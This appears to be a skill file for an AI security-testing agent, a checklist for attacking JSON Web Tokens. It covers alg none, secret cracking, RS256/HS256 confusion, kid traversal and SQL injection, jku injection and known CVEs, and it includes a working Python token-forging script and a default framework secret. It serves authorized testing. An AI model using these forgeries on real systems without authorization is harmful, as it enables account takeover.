---
name: jwt
description: "JSON Web Token (JWT) security testing. Use when a target uses JWTs (alg confusion, weak secrets, claim tampering)."
metadata:
  user-invocable: "true"
  credit: "Start here: written for osm, with ideas from Claude-BugHunter by Sachin Sharma (CC BY 4.0), see LICENSES"
---

# JSON Web Tokens (JWT) Security

## Start here

Use when a cookie, header or answer holds eyJ....eyJ....: log in, then decode the first two parts (base64url).
The aim: a token you changed that the server still believes.

Test, in this order
1. Does the token decide? Without it, and with a character in the middle of the signature changed (the
   last one may stand for the same bytes). Still logged in with the changed one: the signature isn't checked, so just edit the claims.
2. alg none: header {"alg":"none"}, also None, NONE, nOnE; the signature empty, the last dot stays.
3. HS256: a weak secret. hashcat -m 16500 token words.txt, or john; try secret, the app's name, and what
   its JavaScript, .env, source or errors show.
4. RS256: sign as HS256 with the public key as the secret. The key: /jwks.json, /.well-known/jwks.json,
   /public.pem, the site's certificate, or worked out from two tokens (rsa_sign2n). Try the PEM with and
   without its last newline: each is another secret.
5. kid: ../../../../dev/null and an empty secret; a file whose content you know; x' UNION SELECT 'k'-- - and
   secret k.
6. jwk in the header with your own public key; jku or x5u to a key list of yours (also through an open
   redirect or upload on an allowed host). jku is fetched: ssrf too.
7. Claims: sub, id, email, role, admin, tenant. exp long past, and after logout or a new password?
   A token of another app or environment (aud, iss)?
8. ES256 on Java 15 to 18 without the update of April 2022: a signature of zeros (CVE-2022-21449). pac4j-jwt before 4.5.9, 5.7.9, 6.3.3:
   an alg none token encrypted (JWE, five parts) to the server's public key is believed (CVE-2026-29000).

Sign by hand (PyJWT refuses a public key as a secret, and alg none needs care):
```python
import base64, hashlib, hmac, json
b = lambda x: base64.urlsafe_b64encode(x).rstrip(b"=")
def sign(head, claims, secret=b""):
    m = b(json.dumps(head).encode()) + b"." + b(json.dumps(claims).encode())
    return (m + b"." + (b(hmac.new(secret, m, hashlib.sha256).digest()) if head["alg"] == "HS256" else b"")).decode()
print(sign({"alg": "none", "typ": "JWT"}, {"sub": "admin"}))
print(sign({"alg": "HS256", "typ": "JWT"}, {"sub": "admin"}, open("public.pem", "rb").read()))
```
Keep the header's and claims' other fields as they were, kid as well; change one thing at a time.

Proof
- An answer with what only the other user or an admin sees, for a token you signed. Keep the same request with
  your untouched token and with a broken signature (refused) beside it. Use a second account of yours.

Do not report
- Readable claims: a JWT isn't encrypted. Unless there is a secret in them.
- A forged token that gets a 200 with your own data: a session cookie next to it decides.
- No exp, or still valid after logout, as more than low without a way to steal it.

## Reference

- crit: {"alg":"RS256","crit":["x"],"x":1} needs a validly signed token (your own key where the server trusts it): a server that
  accepts an extension it doesn't know skips a check (RFC 7515, 4.1.11). It does not switch off exp.
- jwk in the header: {"alg":"RS256","jwk":{"kty":"RSA","e":"AQAB","n":"..."}}; jku: {"alg":"RS256","jku":"https://YOUR-SERVER/jwks.json"}
- Two kinds of login in one app: an id_token where an access token belongs, a token where an API key belongs, an old API that
  checks less.
- [jwt_tool](https://github.com/ticarpi/jwt_tool): python3 jwt_tool.py TOKEN, then -X a (alg none), -X n (no signature), -X b (empty
  secret), -X p (zero signature, ES256), -X k -pk public.pem (RS256 as HS256), -X i (jwk in the header), -X s -ju URL (jku);
  -C -d words.txt tries secrets.

## Also: AWS load balancer, a known default
- x-amzn-oidc-data is signed by AWS for every load balancer of the region: the app must check "signer" (its own ARN) in the header, else one of yours signs for anybody. Can the app be reached past the balancer?
- ASP.NET Boilerplate and Zero templates: NAME_C421AAEE0D114E9C , with the project's name, as HS256 secret.
